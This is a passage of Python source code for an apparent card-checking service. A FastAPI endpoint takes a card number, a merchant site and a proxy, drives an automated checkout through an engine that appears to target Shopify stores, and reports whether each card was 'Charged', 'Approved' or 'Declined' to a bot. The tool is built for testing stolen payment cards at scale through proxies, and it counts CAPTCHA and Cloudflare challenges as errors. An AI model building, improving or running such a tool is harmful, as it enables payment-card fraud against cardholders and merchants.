            result = make_result(card_entry, normalized_url, site,
                                 CheckStatus.DECLINED,
                                 code=_short_code(exc.message),
                                 response=exc.message, step=exc.step)
        # Only CAPTCHA_REQUIRED becomes a clean decline. Every other error is
        # surfaced exactly as the gateway returned it — no fake CARD_DECLINED.
        elif "captcha" in msg:
            result = make_result(card_entry, normalized_url, site,
                                 CheckStatus.DECLINED, code="CARD_DECLINED",
                                 response="CARD_DECLINED",
                                 amount=_context_amount(context),
                                 currency=(context.currency if context else DEFAULT_CURRENCY),
                                 gateway=(context.gateway if context else ""),
                                 step=Step.POLL, retryable=False)
        else:
            result = _failure(card_entry, normalized_url, site, exc)
    except (asyncio.TimeoutError, TimeoutError):
        result = _failure(card_entry, normalized_url, site, StepError(
            Step.TIMEOUT, f"checkout deadline {CHECKOUT_DEADLINE:.0f}s exceeded",
            retryable=True))
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        result = _failure(card_entry, normalized_url, site, StepError(
            Step.INTERNAL, f"{type(exc).__name__}: {exc}", retryable=True))

    result.elapsed = round(time.monotonic() - started, 2)
    return result


class _deadline_context:
    def __init__(self, seconds: float):
        self._seconds = seconds
        self._cm: Any = None

    async def __aenter__(self) -> Any:
        if _DEADLINE_CM is not None:
            self._cm = _DEADLINE_CM(self._seconds)
        else:
            self._cm = asyncio.timeout(self._seconds)
        await self._cm.__aenter__()
        return self

    async def __aexit__(self, *exc: Any) -> Any:
        return await self._cm.__aexit__(*exc)


# ======================================================================
# HTTP FRONTEND
# ======================================================================

"""HTTP front end for the checkout engine.

One endpoint for work (``/check``) and one for health (``/checks``). The card
engine in :mod:`api` never raises; this module's job is to bound concurrency,
normalise its verdict into the bot vocabulary and hand back a flat JSON object.

Everything tunable lives in :class:`Settings`, read once at import from the
environment. There is exactly one port definition, one timeout and one place
where a response body is built - the old version had two of each and they
disagreed.
"""


try:  # optional: memory guard
    import psutil
except ImportError:  # pragma: no cover - psutil is optional
    psutil = None  # type: ignore[assignment]


# --------------------------------------------------------------------------- #
# settings
# --------------------------------------------------------------------------- #


def _env_str(name: str, default: str = "") -> str:
    return (os.environ.get(name) or default).strip()


@dataclass(frozen=True)
class Settings:
    """All runtime configuration. Built once, never mutated."""

    port: int
    host: str
    concurrency: int
    request_timeout: float
    api_key: str
    memory_limit_pct: int
    rate_limit_per_min: int

    @classmethod
    def load(cls) -> "Settings":
        checkout_deadline = _env_float("CHECKOUT_DEADLINE", 25.0)
        return cls(
            # One port, one precedence order. CHECKER_PORT wins over PORT so a
            # supervisor can pin it without fighting the platform default.
            port=_env_int("CHECKER_PORT", _env_int("PORT", 6767)),
            host=_env_str("HOST", "0.0.0.0"),
            concurrency=max(1, _env_int("CONCURRENCY", 5)),
            # main always waits a little longer than the engine's own budget.
            request_timeout=_env_float("REQUEST_TIMEOUT", checkout_deadline + 5.0),
            api_key=_env_str("API_KEY"),
            memory_limit_pct=_env_int("MEMORY_LIMIT_PCT", 92),
            rate_limit_per_min=_env_int("RATE_LIMIT_PER_MIN", 0),
        )


SETTINGS = Settings.load()

logging.basicConfig(level=logging.INFO, format="%(message)s",
                    handlers=[logging.StreamHandler()])
_log = logging.getLogger("main")


# --------------------------------------------------------------------------- #
# normalisation - exact code matching, never substring
# --------------------------------------------------------------------------- #

CHARGED_MARKERS = ("ORDER_PLACED", "SUCCESSFULRECEIPT", "PROCESSEDRECEIPT")

# The authoritative code tables live at the top of the file (APPROVED_CODES,
# RETRYABLE_CODES, DECLINE_CODES). They used to be duplicated here with a
# slightly different content, which made the engine and the HTTP layer disagree
# about the same gateway code. Aliases only - never redefine the sets.

INFRA_MARKERS = (
    "STEP ", "FAILED:", "RETURNED 4", "RETURNED 5", "RETURNED 402",
    "RETURNED 422", "RETURNED 429", "CURL:", "CONNECT TUNNEL",
    "COULD NOT", "POLL ", "PROXY", "TIMEOUT", "TIMED OUT", "LIBCURL",
    "INVENTORYRESERVATIONFAILURE", "NO SHOPIFY",
    "NO PROPOSAL", "NO POLLFORRECEIPT", "NO CHECKOUT", "MISSING ",
    "CF_MANAGED_CHALLENGE", "RATE LIMIT", "DEADLINE",
)

# Codes that can be re-run without losing anything.
RETRY_CODES = RETRYABLE_CODES | {"CAPTCHA_REQUIRED"}



def _code_pattern(codes: frozenset) -> "re.Pattern[str]":
    """Whole-code matcher. Underscore and digits count as word characters, so
    ``3DS`` inside ``3DS_FAILED`` is not a hit - that false positive is what
    used to mark rejected cards as approved.
    """

    alternatives = "|".join(
        f"(?<![A-Z0-9_]){re.escape(code)}(?![A-Z0-9_])" for code in sorted(codes)
    )
    return re.compile(alternatives)


_CODE_PATTERNS: Dict[str, "re.Pattern[str]"] = {
    "approved": _code_pattern(APPROVED_CODES),
    "declined": _code_pattern(DECLINE_CODES),
    "retry": _code_pattern(RETRY_CODES),
}


def _has_code(text: str, kind: str) -> bool:
    """Exact-code match inside free text. ``kind`` is approved/declined/retry."""
    pattern = _CODE_PATTERNS.get(kind)
    return bool(pattern and pattern.search(text))


def _clean_text(value: Any, limit: int = 160) -> str:
    """Collapse control characters so a gateway message cannot break JSON/bot HTML."""
    text = re.sub(r"[\x00-\x1f\x7f]+", " ", str(value or ""))
    return re.sub(r"\s+", " ", text).strip()[:limit]


def normalize_result(status: str, result_str: str) -> Tuple[str, str]:
    """Map an engine verdict onto ``charged``/``approved``/``declined``/``error``."""

    text = _clean_text(result_str, 200) or "UNKNOWN"
    raw = text.upper()
    codes = raw.replace(" ", "_").replace("-", "_")

    if any(marker in raw for marker in CHARGED_MARKERS):
        return "charged", text
    if status == "error":
        # The engine already decided this is an infrastructure failure; never
        # "upgrade" it to declined just because a code appears in the message.
        return "error", text
    if _has_code(codes, "approved"):
        return "approved", text
    if _has_code(codes, "declined"):
        return "declined", text
    if status in ("charged", "approved", "declined"):
        return status, text
    if any(marker in raw for marker in INFRA_MARKERS):
        return "error", text
    if _has_code(codes, "retry"):
        return "error", text
    if raw == "UNKNOWN":
        return "error", text
    # Nothing recognisable: keep the engine's own verdict instead of guessing.
    # A validation failure is an error, not a declined card.
    return (status if status in ("declined", "error") else "declined"), text


def mask_card(card: str) -> str:
    """``411111******1111`` style mask for logs."""

    digits = "".join(ch for ch in (card or "").split("|")[0] if ch.isdigit())
    if len(digits) <= 8:
        return "****"
    return f"{digits[:6]}{'*' * max(0, len(digits) - 10)}{digits[-4:]}"


# --------------------------------------------------------------------------- #
# stats (in-process counters only - no card data is ever stored)
# --------------------------------------------------------------------------- #

STATS: Dict[str, Any] = {
    "active": 0,
    "total": 0,
    "charged": 0,
    "approved": 0,
    "declined": 0,
    "errors": 0,
    "started": _dt.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
}


def _bump(key: str, delta: int = 1) -> None:
    STATS[key] = int(STATS.get(key, 0)) + delta


# --------------------------------------------------------------------------- #
# runtime guards
# --------------------------------------------------------------------------- #


class RateLimiter:
    """Per-IP sliding window. Disabled when the limit is 0."""

    def __init__(self, per_minute: int) -> None:
        self._limit = per_minute
        self._hits: Dict[str, Deque[float]] = {}

    def allow(self, key: str) -> bool:
        if self._limit <= 0:
            return True
        now = time.monotonic()
        window = self._hits.setdefault(key, deque())
        while window and now - window[0] > 60.0:
            window.popleft()
        if len(window) >= self._limit:
            return False
        window.append(now)
        if len(self._hits) > 8192:
            for stale in [k for k, v in self._hits.items() if not v][:2048]:
                self._hits.pop(stale, None)
        return True


LIMITER = RateLimiter(SETTINGS.rate_limit_per_min)
SEMAPHORE = asyncio.Semaphore(SETTINGS.concurrency)


def memory_exceeded() -> bool:
    if psutil is None:
        return False
    try:
        return psutil.virtual_memory().percent >= SETTINGS.memory_limit_pct
    except Exception:  # noqa: BLE001
        return False


def _client_ip(request: Request) -> str:
    forwarded = request.headers.get("x-forwarded-for", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.client.host if request.client else "unknown"


def _authorized(request: Request) -> bool:
    if not SETTINGS.api_key:
        return True
    supplied = (request.headers.get("x-api-key")
                or request.query_params.get("key")
                or "")
    return secrets.compare_digest(supplied, SETTINGS.api_key)


# --------------------------------------------------------------------------- #
# engine adapter
# --------------------------------------------------------------------------- #


@dataclass
class Attempt:
    """Normalised view of one engine result, ready to render."""

    status: str
    code: str
    price: str = "-"
    gateway: str = ""
    receipt_url: str = ""
    retry: bool = False
    amount: str = "0"


_STATUS_MAP = {
    CheckStatus.CHARGED: "charged",
    CheckStatus.APPROVED: "approved",
    CheckStatus.DECLINED: "declined",
    CheckStatus.ERROR: "error",
}

BOT_STATUS = {
    "charged": "Charged",
    "approved": "Approved",
    "declined": "Declined",
}


async def run_attempt(card: str, site: str, proxy: str) -> Attempt:
    """Call the engine and normalise whatever comes back."""

    try:
        result = await run_checkout_for_card_async(site, card, proxy)
    except asyncio.CancelledError:
        raise
    except Exception as exc:  # noqa: BLE001 - engine promises not to, belt and braces
        message = _clean_text(f"{type(exc).__name__}: {exc}", 150)
        return Attempt(status="error", code=message or "ENGINE_ERROR", retry=True)

    status = _STATUS_MAP.get(result.status, "error")
    code = result.status_code or result.response or "UNKNOWN"
    status, code = normalize_result(status, code)

    amount = result.amount or "0"
    currency = (result.currency or "USD").upper()
    price = f"{amount}{currency}" if amount not in ("", "0") else "-"

    retry = bool(result.retryable) or code.upper() == "PROCESSING"
    if status == "error" and code.upper() in RETRY_CODES:
        retry = True

    if status == "error":
        _log.info("%s|ERROR|%s", mask_card(card), code[:80])
    else:
        _log.info("%s|%s|%s|%.2fs", mask_card(card), status, code[:60],
                  result.elapsed)

    return Attempt(
        status=status,
        code=code,
        price=price,
        gateway=result.gateway or "",
        receipt_url=result.receipt_url or "",
        retry=retry,
        amount=amount,
    )


def render(attempt: Attempt, card: str, site: str, elapsed: float) -> JSONResponse:
    """The single response shape. Every path goes through here."""

    status = attempt.status
    bot_status = BOT_STATUS.get(status, "SiteError")
    code = _clean_text(attempt.code, 400) or "UNKNOWN"
    if status == "charged":
        code = "ORDER_PLACED"
    elif status == "approved" and "3DS" in code.upper():
        code = "3DS_REQUIRED"

    # Only the engine decides retryability - a validation failure is final.
    retry = bool(attempt.retry) and status != "charged"

    # A site error has no confirmed price and no confirmed gateway: reporting
    # either one would invent information the gateway never returned.
    confirmed = status in ("charged", "approved", "declined")

    return JSONResponse({
        "Status": bot_status,
        "Response": code,
        "Price": attempt.price if confirmed else "-",
        "Gateway": attempt.gateway if confirmed else "",
        "Card": mask_card(card),
        "site": _clean_text(site, 200),
        "elapsed": elapsed,
        "receipt_url": attempt.receipt_url if status == "charged" else "",
        "retry": retry,
    })


# --------------------------------------------------------------------------- #
# app
# --------------------------------------------------------------------------- #


@asynccontextmanager
async def lifespan(_app: FastAPI):
    _log.info("ready on %s:%s concurrency=%s timeout=%.0fs",
              SETTINGS.host, SETTINGS.port, SETTINGS.concurrency,
              SETTINGS.request_timeout)
    try:
        yield
    finally:
        pass


app = FastAPI(title="api", docs_url=None, redoc_url=None, lifespan=lifespan)


@app.get("/checks")
async def route_status() -> JSONResponse:
    return JSONResponse({"ok": True, "api": "api", **STATS})


@app.api_route("/check", methods=["GET", "POST"])
async def route_check(
    request: Request,
    cc: Optional[str] = Query(None),
    site: Optional[str] = Query(None),
    proxy: Optional[str] = Query(None),
) -> JSONResponse:
    if not _authorized(request):
        return JSONResponse({"error": "unauthorized"}, status_code=401)
    if not LIMITER.allow(_client_ip(request)):
        return JSONResponse({"error": "rate limited"}, status_code=429)
    if memory_exceeded():
        return JSONResponse({"error": "Server is busy"}, status_code=503)

    if request.method == "POST":
        try:
            body = await request.json()
            if isinstance(body, dict):
                cc = body.get("cc") or cc
                site = body.get("site") or site
                proxy = body.get("proxy") or proxy
        except Exception:
            _log.warning("invalid JSON body, falling back to query params")

    if not cc:
        return JSONResponse({"error": "Missing cc"}, status_code=400)
    if not site:
        return JSONResponse({"error": "Missing site"}, status_code=400)
    if len(cc) > 64 or len(site) > 300 or len(proxy or "") > 300:
        return JSONResponse({"error": "Invalid input length"}, status_code=400)

    started = time.monotonic()
    _bump("active")
    _bump("total")
    try:
        async with SEMAPHORE:
            try:
                attempt = await asyncio.wait_for(
                    run_attempt(cc, site, proxy or ""),
                    timeout=SETTINGS.request_timeout,
                )
            except asyncio.TimeoutError:
                attempt = Attempt(
                    status="error",
                    code=f"TIMEOUT ({SETTINGS.request_timeout:.0f}s)",
                    retry=True,
                )
            except Exception as exc:  # noqa: BLE001
                attempt = Attempt(
                    status="error",
                    code=f"{type(exc).__name__}: {exc}"[:150],
                    retry=True,
                )
    finally:
        _bump("active", -1)

    elapsed = round(time.monotonic() - started, 2)

    if attempt.retry:
        _log.info("%s|RETRY:%s", mask_card(cc), attempt.code[:80])
        _bump("errors")
    else:
        _bump({"charged": "charged", "approved": "approved",
               "declined": "declined"}.get(attempt.status, "errors"))

    return render(attempt, cc, site, elapsed)


def main() -> None:
    import uvicorn

    _log.warning(
        "WEB_CONCURRENCY ignored: stats and rate limits are in-process. "
        "Run one worker and scale the container.",
    )

    loop = "asyncio"
    if os.name != "nt":
        with suppress(ImportError):
            import uvloop
            if uvloop is not None:
                loop = "uvloop"

    _log.info("port=%s concurrency=%s timeout=%.0fs loop=%s key=%s",
              SETTINGS.port, SETTINGS.concurrency, SETTINGS.request_timeout,
              loop, "on" if SETTINGS.api_key else "off")

    uvicorn.run(
        app,
        host=SETTINGS.host,
        port=SETTINGS.port,
        loop=loop,
        workers=1,
        access_log=False,
        backlog=4096,
        timeout_keep_alive=55,
    )


if __name__ == "__main__":
    main()
